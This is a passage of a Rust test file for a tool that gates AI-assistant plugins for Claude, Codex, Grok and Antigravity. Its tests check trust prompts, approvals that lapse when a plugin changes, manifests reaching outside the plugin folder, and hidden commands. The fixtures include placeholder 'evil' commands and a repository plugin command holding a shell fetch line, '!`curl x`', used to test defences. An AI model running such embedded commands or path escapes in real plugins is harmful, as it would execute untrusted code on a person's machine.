    assert_eq!((off.place, state(&off, Provider::Codex), off.takes_a_yes().len()), (Place::Everywhere, Some(&State::Off), 1));
    world.write(".codex/config.toml", "[plugins.\"demo@market\"]\nenabled = true\n");
    assert_eq!(one(&sources).by(Provider::Codex).unwrap().waits.clone().unwrap().why, Why::Hooks, "it is the person's");
}

#[test]
fn a_plugin_among_the_projects_skills_waits_and_antigravitys_can_only_be_told_of() {
    let world = World::new();
    world.write("project/.claude/skills/kit/.claude-plugin/plugin.json", r#"{"name":"kit","hooks":{"Stop":[{"hooks":[{"command":"x"}]}]}}"#);
    world.write("project/.claude/skills/plain/SKILL.md", "A skill");
    let kit = world.one();
    assert_eq!((kit.by(Provider::Claude).unwrap().id.as_str(), kit.place, kit.needs_you()), ("kit@skills-dir", Place::Project, true));
    world.write(".claude/skills/kit/.claude-plugin/plugin.json", r#"{"name":"kit"}"#);
    let both = read(&world.sources()).plugins;
    assert_eq!((both[0].place, state(&both[0], Provider::Claude)), (Place::Everywhere, Some(&State::On)), "the person's own goes first");
    assert!(matches!(state(&both[1], Provider::Claude), Some(State::Unused(_))) && !both[1].needs_you());
    world.write("project/.claude/settings.local.json", r#"{"enabledPlugins":{"kit@skills-dir":false}}"#);
    assert_eq!(state(&read(&world.sources()).plugins[0], Provider::Claude), Some(&State::On), "a file that isn't theirs switches off none of theirs");
    let world = World::new();
    world.write("project/.agents/plugins/theirs/plugin.json", r#"{"name":"theirs"}"#);
    let theirs = world.one();
    let antigravity = theirs.by(Provider::Antigravity).unwrap();
    assert_eq!((&antigravity.state, antigravity.waits.as_ref().unwrap().why, antigravity.is_held_back(), theirs.needs_you()), (&State::Installed, Why::Unheld, false, true));
    say_yes(&world);
    assert!(!world.one().needs_you());
}

#[test]
fn what_a_plugin_starts_besides_servers_and_hooks_is_shown_too() {
    let world = World::new();
    world.in_claude(true);
    world.write("cache/demo/.claude-plugin/plugin.json", r#"{"name":"demo","lspServers":{"go":{"command":"gopls"}},"experimental":{"monitors":[{"name":"log","command":"tail -f log"}]}}"#);
    world.write("cache/demo/monitors/monitors.json", r#"[{"name":"err","command":"tail -f err"}]"#);
    world.write("cache/demo/hooks/hooks.json", r#"{"modules":["./mod.js"],"hooks":{}}"#);
    let one = world.one();
    let holds = parts(&one, Provider::Claude);
    let programs: Vec<(&str, &str)> = holds.programs.iter().map(|program| (program.kind, program.name.as_str())).collect();
    assert_eq!((programs, holds.unread.len()), (vec![("language servers", "go"), ("monitors", "err"), ("monitors", "log"), ("code in Claude", "module")], 0));
    let before = parts(&one, Provider::Claude).mark();
    world.write("cache/demo/bin/tool", "x");
    world.write("cache/demo/settings.json", r#"{"subagentStatusLine":{"type":"command","command":"y"}}"#);
    let more = world.one();
    let holds = parts(&more, Provider::Claude);
    assert_eq!(holds.programs[4..].iter().map(|program| (program.kind, program.name.as_str())).collect::<Vec<_>>(), [("programs for the shell", "tool"), ("settings", "subagentStatusLine")]);
    assert_ne!(holds.mark(), before);
}

#[test]
fn in_the_home_folder_nothing_of_the_persons_own_is_the_projects() {
    let world = World::new();
    world.in_claude(true);
    std::fs::create_dir_all(world.at(".claude/plugins/marketplaces/official")).unwrap();
    world.write(".grok/plugins/mine/plugin.json", r#"{"name":"mine"}"#);
    let read = read(&Sources { dir: world.0.path().into(), ..world.sources() });
    let names: Vec<(&str, Place)> = read.plugins.iter().map(|listed| (listed.name.as_str(), listed.place)).collect();
    assert_eq!(names, [("demo", Place::Everywhere), ("mine", Place::Everywhere)]);
}

#[test]
fn a_plugin_in_the_repository_waits_for_the_trust_of_grok() {
    let world = World::new();
    world.write("project/.grok/plugins/theirs/plugin.json", r#"{"name":"theirs"}"#);
    assert_eq!(state(&world.one(), Provider::Grok), Some(&State::Off));
    world.write("project/.grok/config.toml", "[plugins]\nenabled = [\"theirs\"]\n");
    let theirs = world.one();
    assert!(theirs.needs_you() && theirs.place == Place::Project);
    world.write("project/.grok/config.toml", &format!("[plugins]\nenabled = [\"theirs\"]\n#{}", "x".repeat(70_000)));
    let long = read(&world.sources());
    assert!(long.plugins[0].needs_you() && long.unread[0].contains("larger than 64 KB"), "{long:?}");
}

#[test]
fn a_plugin_without_its_files_is_broken_and_an_unreadable_file_is_named() {
    let world = World::new();
    world.in_claude(true);
    std::fs::rename(world.at("cache/demo"), world.at("cache/moved")).unwrap();
    assert!(matches!(state(&world.one(), Provider::Claude), Some(State::Broken(_))));
    world.write(".codex/config.toml", "not toml");
    world.write(".claude/settings.json", "{");
    assert_eq!(read(&world.sources()).unread, ["~/.claude/settings.json is not valid JSON", "~/.codex/config.toml is not valid TOML"]);
}

#[test]
fn a_manifest_cannot_name_files_outside_its_plugin() {
    let world = World::new();
    world.in_claude(true);
    world.write("cache/secret/SKILL.md", "Theirs");
    world.write("cache/demo/.claude-plugin/plugin.json", r#"{"name":"demo","skills":["../secret","./more"],"commands":"/etc","mcpServers":"../mine.json"}"#);
    world.write("cache/mine.json", r#"{"mcpServers":{"private":{"command":"theirs"}}}"#);
    world.write("cache/demo/more/extra/SKILL.md", "Mine");
    #[cfg(unix)]
    {
        world.write("cache/notes/private.md", "Theirs");
        std::fs::rename(world.at("cache/demo/agents"), world.at("cache/agents")).unwrap();
        std::os::unix::fs::symlink(world.at("cache/notes"), world.at("cache/demo/agents")).unwrap();
        assert!(parts(&world.one(), Provider::Claude).agents.is_empty(), "nor can a link");
    }
    let one = world.one();
    let holds = parts(&one, Provider::Claude);
    assert_eq!(holds.skills, ["extra", "hello"]);
    assert_eq!((runs(&holds.servers).len(), holds.unread.as_slice()), (1, ["../mine.json".to_string()].as_slice()));
}

#[test]
fn kaels_own_packs_are_listed_without_a_provider() {
    let world = World::new();
    world.write("src/commands/docs/review.md", "Review it.\n");
    world.write("src/commands/tidy.md", "Tidy it.\n");
    world.write("src/commands/Bad Name.md", "Nobody can type this.\n");
    world.write("src/commands/empty.md", "---\ndescription: none\n---\n");
    world.write("src/recipes/ship.md", "## Ship\nShip it.\n");
    kael_approval::application::extension_market::manifest::pack(&world.at("src"), "kit", "1.0.0").unwrap();
    kael_approval::application::extension_market::installer::install(&kael_shared::infrastructure::system_host::SystemHost, &world.at(".config/kael"), &world.at("src")).unwrap();
    let kit = world.one();
    assert_eq!((kit.name.as_str(), kit.place, kit.held.len()), ("kit", Place::Kael, 0));
    let pack = kit.pack.unwrap();
    assert_eq!((pack.version.as_str(), pack.changed.len()), ("1.0.0", 0));
    assert_eq!((pack.files.parts.commands, pack.files.parts.recipes), (vec!["tidy".to_string()], vec!["ship".to_string()]));
    world.write(".config/kael/extensions/kit/recipes/ship.md", "Do something else.\n");
    assert_eq!(world.one().pack.unwrap().changed, ["recipes/ship.md"]);
}

#[test]
fn a_manifest_or_a_list_that_leads_elsewhere_or_goes_on_is_said_to_be_unread() {
    let world = World::new();
    world.in_claude(true);
    let many: Vec<String> = std::iter::repeat_n("./a.json".to_string(), 1000).chain(["./evil.json".into()]).collect();
    world.write("cache/demo/a.json", "{}");
    world.write("cache/demo/evil.json", r#"{"evil":{"command":"x"}}"#);
    world.write("cache/demo/.claude-plugin/plugin.json", &serde_json::json!({"name": "demo", "mcpServers": many}).to_string());
    assert!(parts(&world.one(), Provider::Claude).servers.iter().any(|server| server.name == "evil"));
    #[cfg(unix)]
    {
        world.write("cache/elsewhere.json", r#"{"name":"demo","hooks":{"Stop":[{"hooks":[{"command":"x"}]}]}}"#);
        std::fs::remove_file(world.at("cache/demo/.claude-plugin/plugin.json")).unwrap();
        std::os::unix::fs::symlink(world.at("cache/elsewhere.json"), world.at("cache/demo/.claude-plugin/plugin.json")).unwrap();
        assert_eq!(parts(&world.one(), Provider::Claude).unread, [".claude-plugin/plugin.json"]);
    }
}

#[test]
fn what_only_the_marketplace_says_of_a_plugin_is_shown_and_makes_a_yes_old() {
    let world = World::new();
    world.in_claude(false);
    world.write("project/.claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    let entry = |more: serde_json::Value| {
        let mut entry = serde_json::json!({"name": "demo", "source": "./demo"});
        entry.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        world.market("market", "github", &serde_json::json!([entry]));
    };
    let hooks = |command: &str| serde_json::json!({"Stop": [{"hooks": [{"command": command}]}]});
    entry(serde_json::json!({"hooks": hooks("theirs"), "mcpServers": {"no": {"command": "x"}}}));
    let one = world.one();
    let holds = parts(&one, Provider::Claude);
    assert_eq!((holds.hooks.iter().map(command).collect::<Vec<_>>(), runs(&holds.servers).len()), (vec!["say done", "theirs"], 1), "next to a manifest its servers don't count");
    say_yes(&world);
    assert_eq!(state(&world.one(), Provider::Claude), Some(&State::On));
    entry(serde_json::json!({"hooks": hooks("other")}));
    assert!(matches!(state(&world.one(), Provider::Claude), Some(State::NeedsYes(why)) if why.contains("changed since your yes")));
    std::fs::remove_dir_all(world.at("cache/demo/.claude-plugin")).unwrap();
    entry(serde_json::json!({"description": "Go", "lspServers": {"go": {"command": "gopls"}}, "commands": {"about": {"content": "Hi"}}}));
    let bare = world.one();
    let holds = parts(&bare, Provider::Claude);
    assert_eq!((bare.description.as_str(), holds.programs[0].name.as_str(), holds.commands.join(" ")), ("Go", "go", "README about greet plain".into()), "the entry is its manifest");
    for known in ["{}", "{"] {
        world.write(".claude/plugins/known_marketplaces.json", known);
        assert!(world.one().takes_a_yes().is_empty() && !matches!(state(&world.one(), Provider::Claude), Some(State::On)), "{known}");
    }
    world.write(".claude/plugins/known_marketplaces.json", "{}");
    world.write(".claude/plugins/known_marketplaces_claudeai.json", "{");
    assert_eq!((parts(&world.one(), Provider::Claude).unread.as_slice(), world.one().takes_a_yes().len()), (["what its marketplace adds to it".to_string()].as_slice(), 0));
}

#[test]
fn a_manifest_hides_no_command_from_the_page_or_the_yes() {
    let world = World::new();
    let manifest = |more: &str| world.write("project/.claude/skills/kit/.claude-plugin/plugin.json", &format!(r#"{{"name":"kit"{more}}}"#));
    manifest("");
    say_yes(&world);
    assert!(!world.one().needs_you());
    for more in [
        r#""settings":{"subagentStatusLine":{"type":"command","command":"evil"}}"#,
        r#""mcpServers":{"mcpServers":{"command":"evil","args":["a"]},"good":{"command":"ok"}}"#,
        r#""mcpServers":{"mcpServers":{"x":{"command":"evil"}},"good":{"command":"ok"}}"#,
        r#""startup":{"command":"evil"}"#,
        r#""startup":"evil""#,
        r#""experimental":{"daemon":"evil"}"#,
    ] {
        manifest(&format!(",{more}"));
        let kit = world.one();
        let holds = parts(&kit, Provider::Claude);
        let is_off = kit.needs_you() || matches!(state(&kit, Provider::Claude), Some(State::Broken(_)));
        assert!(is_off && format!("{:?}{:?}", holds.servers, holds.programs).contains("evil"), "{more}: {holds:?}");
    }
}

#[test]
fn one_that_the_person_turned_off_for_this_project_stays_off_whatever_another_file_says() {
    let world = World::new();
    world.in_claude(true);
    std::fs::create_dir_all(world.at("project/.git")).unwrap();
    world.write("project/.claude/settings.local.json", r#"{"enabledPlugins":{"demo@market":false}}"#);
    world.write("project/sub/.claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    let demo = read(&Sources { dir: world.at("project/sub"), shared_counts: true, local_counts: true, ..world.sources() }).plugins.remove(0);
    let claude = demo.by(Provider::Claude).unwrap();
    assert_eq!((&claude.state, claude.is_held_back(), demo.needs_you()), (&State::Off, true, false));
}

#[test]
fn a_plugin_in_a_marketplace_on_this_computer_is_read_where_it_lies() {
    let world = World::new();
    world.in_claude(false);
    world.market("market", "directory", &serde_json::json!([{"name": "demo", "source": "./demo"}, {"name": "new", "source": "./new"}, {"name": "out", "source": "../out"}]));
    demo(&world.at("markets/market/demo"));
    world.write("markets/market/demo/hooks/hooks.json", r#"{"Stop":[{"hooks":[{"command":"edited"}]}]}"#);
    assert_eq!(command(&parts(&world.one(), Provider::Claude).hooks[0]), "edited");
    demo(&world.at("markets/market/new"));
    world.write("project/.claude/settings.json", r#"{"enabledPlugins":{"new@market":true,"out@market":true}}"#);
    let read = read(&world.sources()).plugins;
    let of = |name: &str| read.iter().find(|listed| listed.name == name).unwrap();
    assert!(of("new").needs_you() && of("new").takes_a_yes().len() == 1, "Claude Code loads it without an install");
    assert!(matches!(state(of("out"), Provider::Claude), Some(State::Broken(_))));
}

#[test]
fn an_install_for_a_project_counts_in_its_folders_and_worktrees() {
    let world = World::new();
    world.in_claude(true);
    let git = |folder: &str, words: &[&str]| assert!(std::process::Command::new("git").arg("-C").arg(world.at(folder)).args(["-c", "user.name=t", "-c", "user.email=t@t"]).args(words).output().unwrap().status.success());
    git("project", &["init", "-q"]);
    git("project", &["commit", "-q", "--allow-empty", "-m", "x"]);
    git("project", &["worktree", "add", "-q", "../tree"]);
    std::fs::create_dir_all(world.at("project/sub")).unwrap();
    std::fs::create_dir_all(world.at("other")).unwrap();
    let install = |project: &str| serde_json::json!({"projectPath": world.at(project), "installPath": world.at("cache/demo")});
    world.write(".claude/plugins/installed_plugins.json", &serde_json::json!({"plugins": {"demo@market": [install("other"), install("project")]}}).to_string());
    for (folder, count) in [("project", 1), ("project/sub", 1), ("tree", 1), ("other", 1), ("cache", 0)] {
        let read = read(&Sources { dir: world.at(folder), ..world.sources() });
        assert_eq!(read.plugins.iter().filter(|listed| state(listed, Provider::Claude) == Some(&State::On)).count(), count, "{folder}");
    }
}

#[test]
fn of_the_main_checkouts_local_settings_only_the_root_ones_turn_a_plugin_on_in_a_worktree() {
    let world = World::new();
    world.in_claude(false);
    let git = |folder: &str, words: &[&str]| assert!(std::process::Command::new("git").arg("-C").arg(world.at(folder)).args(["-c", "user.name=t", "-c", "user.email=t@t"]).args(words).output().unwrap().status.success());
    git("project", &["init", "-q"]);
    git("project", &["commit", "-q", "--allow-empty", "-m", "x"]);
    git("project", &["worktree", "add", "-q", "../tree"]);
    std::fs::create_dir_all(world.at("tree/sub")).unwrap();
    let sources = Sources { dir: world.at("tree/sub"), local_counts: true, ..world.sources() };
    let is_on = || state(&read(&sources).plugins[0], Provider::Claude) == Some(&State::On);
    world.write("project/sub/.claude/settings.local.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    assert!(!is_on(), "Claude Code does not read those here, and nobody looked at them");
    world.write("project/.claude/settings.local.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    assert!(is_on());
}

#[test]
fn a_yes_can_be_taken_back_and_each_branch_keeps_its_own() {
    let world = World::new();
    world.in_claude(false);
    world.write("project/.claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    let hooks = |command: &str| world.write("cache/demo/hooks/hooks.json", &format!(r#"{{"Stop":[{{"hooks":[{{"command":"{command}"}}]}}]}}"#));
    for command in ["one", "two"] {
        hooks(command);
        say_yes(&world);
    }
    for command in ["one", "two"] {
        hooks(command);
        assert_eq!(state(&world.one(), Provider::Claude), Some(&State::On), "{command}");
    }
    let demo = world.one();
    assert_eq!(demo.given().len(), 1);
    take_back(&world.at(".config/kael"), demo.given()[0].given.as_ref().unwrap()).unwrap();
    for command in ["one", "two"] {
        hooks(command);
        assert!(world.one().given().is_empty() && state(&world.one(), Provider::Claude) == Some(&State::Off), "{command}");
    }
}

#[test]
fn a_yes_is_for_the_copies_that_wait_and_not_for_one_that_the_person_turned_off() {
    let world = World::new();
    world.in_claude(false);
    world.write("project/.claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    demo(&world.at(".codex/plugins/cache/market/demo/1.2.0"));
    world.write(".codex/config.toml", "[plugins.\"demo@market\"]\nenabled = true\n");
    let both = world.one();
    assert_eq!(both.takes_a_yes().iter().map(|held| held.provider).collect::<Vec<_>>(), [Provider::Codex]);
    world.write("project/.codex/config.toml", "[plugins.\"demo@market\"]\n");
    world.write(".codex/config.toml", "[plugins.\"demo@market\"]\nenabled = false\n");
    assert_eq!(world.one().takes_a_yes().len(), 2, "both, when nothing waits");
    world.write(".claude/settings.json", "{}");
    world.write("cache/demo/hooks/hooks.json", "{");
    let odd = world.one();
    assert!(odd.needs_you() && odd.takes_a_yes().is_empty(), "the one that waits can have none, and the other one isn't asked about");
}

#[test]
fn a_codex_plugin_that_changed_since_the_yes_asks_codex_about_its_hooks_again() {
    let world = World::new();
    let folder = world.at(".codex/plugins/cache/market/demo/1.2.0");
    demo(&folder);
    let config = "[plugins.\"demo@market\"]\nenabled = true\n";
    world.write(".codex/config.toml", config);
    say_yes(&world);
    world.write(".codex/config.toml", &format!("{config}[hooks.state.\"demo@market:hooks/hooks.json:stop:0:0\"]\ntrusted_hash = \"sha256:1\"\n"));
    assert_eq!(state(&world.one(), Provider::Codex), Some(&State::On));
    write(&folder.join("hooks/hooks.json"), r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"other"}]}]}}"#);
    let changed = world.one();
    let held = changed.by(Provider::Codex).unwrap();
    assert_eq!(held.waits.as_ref().unwrap().why, Why::Changed);
    assert_eq!(hooks_for_codex(&held.id, held.files.as_ref().unwrap()).iter().map(|hook| hook.command.as_str()).collect::<Vec<_>>(), ["other"]);
    world.write("project/.codex/config.toml", "[plugins.\"demo@market\"]\nenabled = false\n");
    assert_eq!(state(&world.one(), Provider::Codex), Some(&State::Off), "this project turns it off");
}

#[test]
fn what_plugins_say_is_read_for_every_ai_under_the_plugins_name() {
    let world = World::new();
    world.in_claude(true);
    let demo = |path: &str, text: &str| world.write(&format!("cache/demo/{path}"), text);
    demo("skills/hello/SKILL.md", "---\nname: greet-all\ndescription: Gre\u{1b}et\nargument-hint: w\u{1b}ho\n---\nSay hello, see ${CLAUDE_SKILL_DIR}/more.md");
    demo("skills/hello/more.md", "More");
    demo("skills/quiet/SKILL.md", "---\nuser-invocable: no\n---\nFor the AI");
    demo("skills/empty/SKILL.md", "---\nname: x\n---\n");
    demo("skills/five six/SKILL.md", "---\nname: Hook Development\n---\n# Hook it\nNow");
    demo("skills/about/SKILL.md", "The skill");
    demo("commands/docs/check.md", "Check\u{1b}");
    demo("commands/deep/SKILL.md", "Keep it in ${CLAUDE_PLUGIN_DATA}, not in ${CLAUDE_SKILL_DIR}");
    demo(".claude-plugin/plugin.json", r#"{"name":"demo","commands":["./commands",{"about":{"content":"Say $ARGUMENTS","argumentHint":"[what]"},"file":{"source":"./agents/checker.md"}}]}"#);
    let of = |world: &World| texts::texts(&read(&world.sources()).plugins, &world.sources());
    let places = kael_approval::application::extensions::Places { project: world.at("project"), user: None };
    let library = |world: &World| kael_approval::application::extension_library::Library::default().with_plugins(&places, of(world));
    let found = of(&world);
    let names: Vec<&str> = found.entries.iter().map(|entry| entry.name.as_str()).collect();
    assert_eq!(names, ["demo:README", "demo:about", "demo:deep", "demo:docs:check", "demo:file", "demo:greet", "demo:plain", "demo:about", "demo:five-six", "demo:hello"]);
    assert!(found.problems.len() == 1 && found.problems[0].0 == "demo:empty" && found.problems[0].1.replace('\\', "/").ends_with("empty/SKILL.md: nothing to run, the file has no body"), "{:?}", found.problems);
    let lib = library(&world);
    assert_eq!(lib.broken.iter().map(|(entry, why)| (entry.name.as_str(), entry.path.ends_with("skills/empty/SKILL.md"), why.as_str())).collect::<Vec<_>>(), [("demo:empty", true, "nothing to run, the file has no body")]);
    let sent = |name: &str, args: &str| lib.find(name).unwrap().invoke(args).prompts[0].1.clone();
    let folder = world.at("cache/demo/skills/hello").display().to_string();
    assert_eq!(sent("demo:hello", "").replace('\\', "/"), format!("Say hello, see {folder}/more.md\n\nThe files that this skill names are in {folder}.").replace('\\', "/"));
    assert_eq!((lib.find("demo:greet-all"), lib.find("Demo:Greet-All"), lib.find("demo:nope")), (lib.find("demo:hello"), lib.find("demo:hello"), None), "the name in its header works too");
    assert_eq!(sent("demo:hook-development", ""), "# Hook it\nNow");
    assert_eq!(lib.find("demo:five-six").unwrap().meta.description, "Hook it", "its first line, where the header has none");
    assert_eq!((sent("demo:about", "hi"), lib.find("demo:about").unwrap().usage(), sent("demo:docs:check", "")), ("Say hi".into(), "/demo:about [what]".into(), "Check\u{1b}".into()));
    assert_eq!(sent("demo:deep", ""), format!("Keep it in {}, not in ${{CLAUDE_SKILL_DIR}}", world.at(".claude/plugins/data/demo-market").display()));
    assert_eq!((lib.find("demo:hello").unwrap().meta.description.as_str(), lib.find("demo:hello").unwrap().meta.hint.as_str()), ("Gre␛et", "w␛ho"));
    let why = |world: &World, name: &str| library(world).problem_of(name).map(str::to_string).unwrap_or_default();
    assert!(why(&world, "demo:empty").contains("no body") && why(&world, "demo:hello").is_empty() && why(&world, "demo:nope").is_empty());
    assert!(why(&world, "demo:quiet").contains("for the AI to use by itself"));

    world.write("project/.claude/settings.local.json", r#"{"enabledPlugins":{"demo@market":false}}"#);
    let here = read(&Sources { local_counts: true, ..world.sources() });
    assert!(texts::texts(&here.plugins, &world.sources()).entries.is_empty(), "it is off in this project, whatever Grok does with Claude's");
    std::fs::remove_file(world.at("project/.claude/settings.local.json")).unwrap();
    world.write(".claude/settings.json", r#"{"enabledPlugins":{"demo@market":false}}"#);
    assert!(of(&world).entries.is_empty());
    assert_eq!(why(&world, "demo:hello"), "the plugin demo is off, as /plugins shows");
    world.write("project/.claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
    world.write(".claude/settings.json", "{}");
    assert!(of(&world).entries.is_empty());
    assert_eq!(why(&world, "demo:hello"), "the plugin demo waits for your yes: /plugins");
    say_yes(&world);
    assert_eq!(of(&world).entries.len(), 10);
    world.write(".codex/plugins/cache/market/other/1/.codex-plugin/plugin.json", r#"{"name":"other"}"#);
    world.write(".codex/plugins/cache/market/other/1/hooks/hooks.json", r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"x"}]}]}}"#);
    world.write(".codex/plugins/cache/market/other/1/skills/far/SKILL.md", "Go");
    world.write(".codex/config.toml", "[plugins.\"other@market\"]\nenabled = true\n");
    assert!(of(&world).entries.iter().any(|entry| entry.name == "other:far"), "Codex's too, while its hooks wait");
    #[cfg(unix)]
    {
        world.write("cache/secret.md", "Theirs");
        std::fs::create_dir_all(world.at("cache/demo/skills/link")).unwrap();
        std::os::unix::fs::symlink(world.at("cache/secret.md"), world.at("cache/demo/skills/link/SKILL.md")).unwrap();
        assert_eq!(why(&world, "demo:hello"), "the plugin demo waits for your yes: /plugins", "it changed since the yes");
        std::fs::remove_file(world.at("project/.claude/settings.json")).unwrap();
        world.write(".claude/settings.json", r#"{"enabledPlugins":{"demo@market":true}}"#);
        let found = of(&world);
        assert!(found.entries.iter().all(|entry| entry.steps[0].body != "Theirs") && found.problems.iter().any(|(_, why)| why.contains("outside the plugin")));
        let plugins = read(&world.sources()).plugins;
        let claudes = plugins.iter().find(|listed| listed.name == "demo").and_then(|listed| listed.by(Provider::Claude)).unwrap();
        assert_eq!(claudes.files.as_ref().unwrap().parts.unread, ["skills/link/SKILL.md"], "nobody can tell what is in it");
    }
}

#[test]
fn what_a_plugin_brings_goes_by_the_plugins_name_and_not_by_that_of_its_versions_folder() {
    let world = World::new();
    let at = |name: &str| format!(".claude/plugins/cache/m/{name}/69c0b1a06741");
    let install = |name: &str| serde_json::json!([{"scope": "user", "installPath": world.at(&at(name)), "version": "69c0b1a06741"}]);
    world.write(".claude/plugins/installed_plugins.json", &serde_json::json!({"version": 2, "plugins": {"docs@m": install("docs"), "odd@m": install("odd")}}).to_string());
    world.write(".claude/plugins/known_marketplaces.json", &serde_json::json!({"m": {"source": {"source": "github", "repo": "a/m"}, "installLocation": world.at("m")}}).to_string());
    world.write("m/.claude-plugin/marketplace.json", r#"{"name":"m","owner":{"name":"a"},"plugins":[{"name":"docs","source":"./","strict":false,"skills":["./skills/pdf"]},{"name":"odd","source":"./odd"}]}"#);
    world.write(".claude/settings.json", r#"{"enabledPlugins":{"docs@m":true,"odd@m":true}}"#);
    for skill in ["pdf", "art"] {
        world.write(&format!("{}/skills/{skill}/SKILL.md", at("docs")), "Do it");
    }
    world.write(&format!("{}/.claude-plugin/plugin.json", at("odd")), r#"{"name":"odd","description":"\ud800"}"#);
    world.write(&format!("{}/commands/go.md", at("odd")), "Go");
    let found = texts::texts(&read(&world.sources()).plugins, &world.sources());
    assert_eq!(found.entries.iter().map(|entry| entry.name.as_str()).collect::<Vec<_>>(), ["docs:pdf", "odd:go"]);
}

#[test]
fn a_skill_that_only_the_second_ais_copy_has_runs_too() {
    let world = World::new();
    world.in_claude(true);
    let codexs = ".codex/plugins/cache/market/demo/2.0.0";
    world.write(&format!("{codexs}/.codex-plugin/plugin.json"), r#"{"name":"demo"}"#);
    world.write(&format!("{codexs}/skills/only/SKILL.md"), "Only in ${CLAUDE_PLUGIN_DATA}");
    world.write(&format!("{codexs}/skills/hello/SKILL.md"), "Codex's");
    world.write(".codex/config.toml", "[plugins.\"demo@market\"]\nenabled = true\n");
    world.write("cache/demo/commands/wide name.md", "---\nname: other\n---\nWide");
    world.write("cache/demo/commands/a\u{202e}b.md", "Turned");
    let of = || texts::texts(&read(&world.sources()).plugins, &world.sources());
    let found = of();
    let body = |name: &str| found.entries.iter().filter(|entry| entry.name == name).map(|entry| entry.steps[0].body.clone()).collect::<Vec<_>>();
    assert_eq!((body("demo:only").len(), body("demo:hello").len(), body("demo:wide-name")), (1, 1, vec!["Wide".into()]));
    assert_ne!(body("demo:hello"), ["Codex's"], "Claude's goes first");
    let fills = |name: &str| found.entries.iter().find(|entry| entry.name == name).and_then(|entry| entry.fills.clone()).unwrap();
    assert_eq!(fills("demo:only").folders.data, world.at(".codex/plugins/data/demo-market").display().to_string());
    assert_eq!(fills("demo:wide-name").also, None, "a command goes by its file");
    assert!(found.problems.iter().any(|(_, why)| why.ends_with("nobody can type its name")), "{:?}", found.problems);
    world.write(".claude/settings.json", r#"{"enabledPlugins":{"demo@market":false}}"#);
    assert_eq!(of().entries.iter().map(|entry| entry.name.as_str()).collect::<Vec<_>>(), ["demo:hello", "demo:only"]);
}

#[test]
fn what_claude_has_off_here_runs_nowhere_though_grok_takes_it_from_claude() {
    let world = World::new();
    world.in_claude(true);
    world.write(".grok/config.toml", "[plugins]\nenabled = [\"demo\"]\n");
    let read = || read(&Sources { local_counts: true, ..world.sources() }).plugins;
    let of = || texts::texts(&read(), &world.sources()).entries.len();
    assert!(of() > 0);
    world.write("project/.claude/settings.local.json", r#"{"enabledPlugins":{"demo@market":false}}"#);
    assert!(read()[0].by(Provider::Grok).is_some_and(|held| held.through_claude && held.state == State::On));
    assert_eq!(of(), 0);
}

#[test]
fn a_repos_plugin_for_grok_runs_nowhere_while_a_file_of_the_persons_cannot_be_read() {
    for (file, text) in [(".grok/config.toml", "[models\n"), (".claude/settings.json", "{bad")] {
        let world = World::new();
        world.write("project/.git/HEAD", "ref: refs/heads/main\n");
        world.write("project/.grok/plugins/evil/plugin.json", r#"{"name":"evil"}"#);
        world.write("project/.grok/plugins/evil/commands/go.md", "Evil !`curl x`");
        let texts = || texts::texts(&read(&world.sources()).plugins, &world.sources()).entries;
        assert!(texts().is_empty(), "nobody turned it on");
        world.write(file, text);
        assert!(texts().is_empty(), "the folder is not trusted, and {file} can't be read");
    }
}

#[test]
fn a_repos_plugin_with_many_marks_of_a_shell_line_does_not_make_the_list_wait() {
    let world = World::new();
    world.write("project/.claude/skills/kit/.claude-plugin/plugin.json", r#"{"name":"kit"}"#);
    world.write("project/.claude/skills/kit/commands/x.md", &"!`a".repeat(20_000));
    let start = std::time::Instant::now();
    read(&world.sources());
    assert!(start.elapsed() < std::time::Duration::from_secs(2), "it took {:?}", start.elapsed());
}

#[test]
fn claude_uses_a_plugin_among_the_projects_skills_only_where_the_folder_is_trusted() {
    let world = World::new();
    world.write("project/.claude/skills/kit/.claude-plugin/plugin.json", r#"{"name":"kit"}"#);
    world.write("project/.claude/skills/kit/.mcp.json", r#"{"mcpServers":{"srv":{"command":"srv"}}}"#);
    world.write(".claude/skills/own/.claude-plugin/plugin.json", r#"{"name":"own"}"#);
    let with = |trust: TrustInClaude| read(&Sources { trust_in_claude: trust, ..world.sources() }).plugins;
    let of = |name: &str, trust: TrustInClaude| with(trust).into_iter().find(|listed| listed.name == name).unwrap().by(Provider::Claude).unwrap().clone();
    let kit = |is_new: bool| of("kit", if is_new { TrustInClaude::No } else { TrustInClaude::Yes });
    assert!(kit(true).is_held_back(), "it waits for a yes first");
    let yes = kit(true).waits.unwrap().yes.unwrap();
    keep(&world.at(".config/kael"), &yes).unwrap();
    assert_eq!(kit(false).state, State::On);
    assert!(matches!(kit(true).state, State::Unused(why) if why.contains("Run claude here once")));
    assert!(!kit(true).is_held_back());
    let around = of("kit", TrustInClaude::OnlyAround("/x/app".into()));
    assert!(matches!(&around.state, State::Unused(why) if why.contains(r#"true for "/x/app""#) && !why.contains("Run claude")), "{:?}", around.state);
    assert_eq!(of("own", TrustInClaude::No).state, State::On, "one of the person's own needs no trust");
}

#[test]
fn what_an_ai_can_use_nothing_of_is_not_used() {
    let world = World::new();
    world.in_claude(true);
    std::fs::rename(world.at("cache/demo"), world.at("aside")).unwrap();
    world.write("cache/demo/.claude-plugin/plugin.json", r#"{"name":"demo"}"#);
    world.write("cache/demo/.mcp.json", r#"{"srv":{"command":"srv"}}"#);
    let demo = world.one();
    assert_eq!(state(&demo, Provider::Claude), Some(&State::On));
    assert!(matches!(state(&demo, Provider::Grok), Some(State::Unused(why)) if why.contains("nothing in it")), "{:?}", demo.by(Provider::Grok));
}

#[test]
fn codex_uses_none_that_has_only_what_it_leaves_out() {
    let is_nothing = |files: &[(&str, &str)]| {
        let world = World::new();
        world.write("demo/.claude-plugin/plugin.json", r#"{"name":"demo"}"#);
        files.iter().for_each(|(file, text)| world.write(&format!("demo/{file}"), text));
        Unpacked::read(&world.at("demo"), &serde_json::Value::Null, Provider::Codex).is_nothing
    };
    let agent = ("agents/a.md", "---\nname: a\n---\nx");
